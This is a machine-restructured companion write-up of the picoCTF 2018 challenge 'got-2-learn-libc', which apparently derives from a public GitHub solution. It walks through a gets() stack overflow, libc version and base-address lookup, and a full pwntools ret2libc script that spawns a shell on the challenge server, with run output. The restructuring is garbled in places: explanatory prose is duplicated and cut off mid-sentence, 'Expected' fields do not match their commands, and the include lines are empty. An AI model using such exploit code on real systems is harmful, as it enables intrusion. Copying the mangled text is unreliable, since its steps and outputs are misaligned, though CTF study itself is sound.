# got-2-learn-libc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B49CAE0F2FA00EAD`
> Repository: Dvd848/CTFs
> Original path: 2018_picoCTF/got-2-learn-libc.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/got-2-learn-libc.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** picoCTF
**Difficulty:** 

## Description

This program gives you the address of some system calls. Can you get a shell?

## Concept

This program gives you the address of some system calls. Can you get a shell?

## Objective

Reproduce the documented solution for got-2-learn-libc and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Step #1: Identify LibC Version
- Step #1: Identify LibC Version (command 2)
- Step #1: Identify LibC Version (command 3)

## Tools

python, pwntools, file

## Phases

### analysis: Description:

This program gives you the address of some system calls. Can you get a shell?

```c
#include 
#include 
#include 
#include 
#include 

#define BUFSIZE 148
#define FLAGSIZE 128

char useful_string[16] = "/bin/sh"; /* Maybe this can be used to spawn a shell? */

void vuln(){
  char buf[BUFSIZE];
  puts("Enter a string:");
  gets(buf);
  puts(buf);
  puts("Thanks! Exiting now...");
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  
  // Set the gid to the effective gid
  // this prevents /bin/sh from dropping the privileges
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  puts("Here are some useful addresses:\n");

  printf("puts: %p\n", puts);
  printf("fflush %p\n", fflush);
  printf("read: %p\n", read);
  printf("write: %p\n", write);
  printf("useful_string: %p\n", useful_string);

  printf("\n");
  
  vuln();

  
  return 0;
}
```

### analysis: Step #1: Identify LibC Version

For this, we just need to run the program on the server and check the output: Now that we have several libc function addresses, it's possible to use an online service such as libc database search or download locally the libc-database tool in order to locate the correct libc version: The remote version is libc6-i386_2.23-0ubuntu10_amd64. Note that we've only entered the last 3 digits of the address, since usually anything more isn't needed. Also note that when running the program locally, we get

```bash
user@pico-2018-shell-3:/problems/got-2-learn-libc_0_4c2b153da9980f0b2d12a128ff19dc3f$ ./vuln
Here are some useful addresses:

puts: 0xf7664140
fflush 0xf7662330
read: 0xf76d9350
write: 0xf76d93c0
useful_string: 0x5661c030

Enter a string:
Test
Test
Thanks! Exiting now...
```

**Expected:** root@kali:~/utils/libc-database# ./find fflush 330 read 350 write 3c0 puts 140
ubuntu-xenial-amd64-libc6-i386 (id libc6-i386_2.23-0ubuntu10_amd64)

### analysis: Step #1: Identify LibC Version (command 2)

For this, we just need to run the program on the server and check the output: Now that we have several libc function addresses, it's possible to use an online service such as libc database search or download locally the libc-database tool in order to locate the correct libc version: The remote version is libc6-i386_2.23-0ubuntu10_amd64. Note that we've only entered the last 3 digits of the address, since usually anything more isn't needed. Also note that when running the program locally, we get

```bash
root@kali:/media/sf_CTFs/pico/got-2-learn-libc# ./vuln
Here are some useful addresses:

puts: 0xf7dc0e30
fflush 0xf7dbefd0
read: 0xf7e3f130
write: 0xf7e3f200
useful_string: 0x5660f030

Enter a string:
Test
Test
Thanks! Exiting now...
```

**Expected:** root@kali:~/utils/libc-database# ./find fflush 330 read 350 write 3c0 puts 140
ubuntu-xenial-amd64-libc6-i386 (id libc6-i386_2.23-0ubuntu10_amd64)

### analysis: Step #1: Identify LibC Version (command 3)

For this, we just need to run the program on the server and check the output: Now that we have several libc function addresses, it's possible to use an online service such as libc database search or download locally the libc-database tool in order to locate the correct libc version: The remote version is libc6-i386_2.23-0ubuntu10_amd64. Note that we've only entered the last 3 digits of the address, since usually anything more isn't needed. Also note that when running the program locally, we get

```bash
root@kali:/media/sf_CTFs/pico/got-2-learn-libc# ldd vuln
        linux-gate.so.1 (0xf7fb5000)
        libc.so.6 => /lib32/libc.so.6 (0xf7dbf000)
        /lib/ld-linux.so.2 (0xf7fb7000)
```

**Expected:** root@kali:~/utils/libc-database# ./find fflush 330 read 350 write 3c0 puts 140
ubuntu-xenial-amd64-libc6-i386 (id libc6-i386_2.23-0ubuntu10_amd64)

### analysis: Step #2: Identify LibC Base

Now that we have the libc version and the runtime address of a libc function, we can identify the libc runtime base address by performing the following calculation: libc_base = runtime_address_of_func - symbol_address_of_func. In our case, we will take read() as an example. We already have the runtime address from the program output (0xf76d9350), we can use libc-database to get the symbol address: Therefore: libc_base = 0xf76d9350 - 0x000d4350 = 0xf7605000 It's usually a good sign that the resul

```bash
root@kali:~/utils/libc-database# ./dump libc6-i386_2.23-0ubuntu10_amd64 read
offset_read = 0x000d4350
```

**Expected:** output (0xf76d9350), we can use libc-database to get the symbol address: Therefore: libc_base = 0xf76d9350 - 0x000d4350 = 0xf7605000 It's usually a good sign that the result is 4K aligned.

### analysis: Step #3: Find system() Offset

Now that we have the runtime libc base address and version, we can perform the following calculation in order to get the runtime address of any libc function (or object): requested_runtime_address = libc_base_address + libc_symbol_address. For example, if we want to call system(), we first need to find the symbol address: We then just calculate: 0xf7605000 + 0x0003a940 = 0xf763f940.

```bash
root@kali:~/utils/libc-database# ./dump libc6-i386_2.23-0ubuntu10_amd64 system
offset_system = 0x0003a940
```

### exploitation: Step #4: From Buffer Overflow to Shell

The buffer overflow here is very simple: BUFSIZE is defined as 148, so any input larger than that will overflow the buffer and allow us to take over the stack (and therefore the program execution flow). We want to call system() with the following parameter, which will give us a shell: The offset of the string is also kindly printed by the program: The stack layout before the overflow is as follows: After the overflow, we will override it as follows: When the vuln function returns, it pops ebp an

```c
char buf[BUFSIZE];
  puts("Enter a string:");
  gets(buf);
  puts(buf);
```

**Expected:** useful_string: 0x5661c030

### exploitation: Step #4: From Buffer Overflow to Shell (command 2)

The buffer overflow here is very simple: BUFSIZE is defined as 148, so any input larger than that will overflow the buffer and allow us to take over the stack (and therefore the program execution flow). We want to call system() with the following parameter, which will give us a shell: The offset of the string is also kindly printed by the program: The stack layout before the overflow is as follows: After the overflow, we will override it as follows: When the vuln function returns, it pops ebp an

```c
char useful_string[16] = "/bin/sh"; /* Maybe this can be used to spawn a shell? */
```

**Expected:** useful_string: 0x5661c030

### exploitation: Step #4: From Buffer Overflow to Shell (command 3)

The buffer overflow here is very simple: BUFSIZE is defined as 148, so any input larger than that will overflow the buffer and allow us to take over the stack (and therefore the program execution flow). We want to call system() with the following parameter, which will give us a shell: The offset of the string is also kindly printed by the program: The stack layout before the overflow is as follows: After the overflow, we will override it as follows: When the vuln function returns, it pops ebp an

Documented artifact:
+---------+
| old ebp | <-- ebp
+---------+
| ret     | <-- ebp + 0x4
+---------+

**Expected:** useful_string: 0x5661c030

### analysis: Scripting with pwntools

Putting it all together: Output: The flag: <REDACTED_FLAG>

```python
from pwn import *
import argparse
import os

EXECUTABLE = "vuln"
LOCAL_PATH = "./"
REMOTE_PATH = "/problems/got-2-learn-libc_0_4c2b153da9980f0b2d12a128ff19dc3f/"
SSH_SERVER = "2018shell3.picoctf.com"

def get_process_path(is_ssh = False):
    if is_ssh or os.path.exists(REMOTE_PATH):
        return REMOTE_PATH + EXECUTABLE
    else:
        return LOCAL_PATH + EXECUTABLE

def get_process(ssh_user = None):
    is_ssh = ssh_user is not None
    path = get_process_path(is_ssh)
    params = {"argv": path, "cwd": os.path.dirname(path)}
    if is_ssh:
        s = ssh(host=SSH_SERVER, user=ssh_user)
        p = s.process(**params)
    else:
        p = process(**params)
    return p

def get_overflow_offset():
    # It's problematic to create a core dump on an NTFS file system,
    # so reconfigure core dumps to be created elsewhere
	os.system("echo ~/core/core_dump > /proc/sys/kernel/core_pattern")

	proc = process(get_process_path())
	payload = cyclic(200)
	proc.sendlineafter("Enter a string:", payload)
	proc.wait()
	offset = cyclic_find(proc.corefile.eip)
	log.info("Overflow offset: {}".format(offset))
	return offset

parser = argparse.ArgumentParser()
parser.add_argument("-s", "--ssh_user", help="Connect via SSH with the given username", required = True)
args = parser.parse_args()

offset = get_overflow_offset()
e = ELF(get_process_path())
context.binary = e.path
libc = ELF(LOCAL_PATH + "libc6-i386_2.23-0ubuntu10_amd64.so")

p = get_process(args.ssh_user)
output = p.recvuntil("Enter a string:")

binsh = int(re.search("useful_string: 0x([0-9a-f]+)", output, re.MULTILINE).group(1), 16)
log.info("Address of /bin/sh: {}".format(hex(binsh)))

addr_read = int(re.search("read: 0x([0-9a-f]+)", output, re.MULTILINE).group(1), 16)
log.info("Address of read(): {}".format(hex(addr_read)))

libc_base = addr_read - libc.symbols["read"]
log.info("libc base: {}".format(hex(libc_base)))

#Rebase libc
libc.address = libc_base

#Not needed since libc was rebased: system_addr = p32(libc_base + libc.symbols["system"])
system_addr = libc.symbols["system"]
log.info("Address of system(): {}".format(hex(libc.symbols["system"])))

r = ROP(libc)
r.system(binsh)

print r.dump()

payload = fit({offset: str(r)})

p.sendline(payload)
p.interactive()
```

**Expected:** root@kali:/media/sf_CTFs/pico/got-2-learn-libc# python exploit.py --ssh_user $pico_ssh_user
[+] Starting local process './vuln': pid 4036
[*] Process './vuln' stopped with exit code -11 (SIGSEGV) (pid 4036)
[+] Parsing corefile...: Done
[*] '/media/sf_CTFs/pico/got-2-learn-libc/core.4036'
    Arch:      i386-32-little
    EIP:       0x62616170
    ESP:       0xff8a2090
    Exe:       '/media/sf_CTFs/pico/got-2-learn-libc/vuln' (0x565ce000)
    Fault:     0x62616170
[*] Overflow offset: 160
[*] '/media/sf_CTFs/pico/got-2-learn-libc/vuln'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
[*] '/media/sf_CTFs/pico/got-2-learn-libc/libc6-i386_2.23-0ubuntu10_amd64.so'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Connecting to 2018shell3.picoctf.com on port 22: Done
[*] user@2018shell3.picoctf.com:
    Distro    U

## Source

- Repository: `Dvd848/CTFs`
- Path: `2018_picoCTF/got-2-learn-libc.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2018_picoCTF/got-2-learn-libc.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
